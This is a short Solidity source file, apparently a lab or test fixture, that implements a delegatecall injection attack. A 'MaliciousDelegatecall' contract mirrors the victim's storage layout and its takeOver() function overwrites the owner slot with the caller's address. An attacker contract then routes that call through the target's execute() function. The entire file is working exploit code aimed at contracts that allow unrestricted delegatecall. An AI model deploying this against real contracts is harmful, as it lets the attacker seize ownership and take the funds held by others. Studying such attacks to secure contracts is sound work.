// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IDelegatecallTarget {
    function execute(address target, bytes calldata data) external;
}

// Malicious contract with the same storage layout
contract MaliciousDelegatecall {
    address public owner;
    uint256 public value;

    function takeOver() external {
        owner = msg.sender;
        value = 1337;
    }
}

contract AttackerDelegatecall {
    IDelegatecallTarget public target;
    MaliciousDelegatecall public malicious;

    constructor(address targetAddress) {
        target = IDelegatecallTarget(targetAddress);
        malicious = new MaliciousDelegatecall();
    }

    // Execute the delegatecall injection attack
    function attack() external {
        target.execute(address(malicious), abi.encodeWithSelector(MaliciousDelegatecall.takeOver.selector));
    }
}
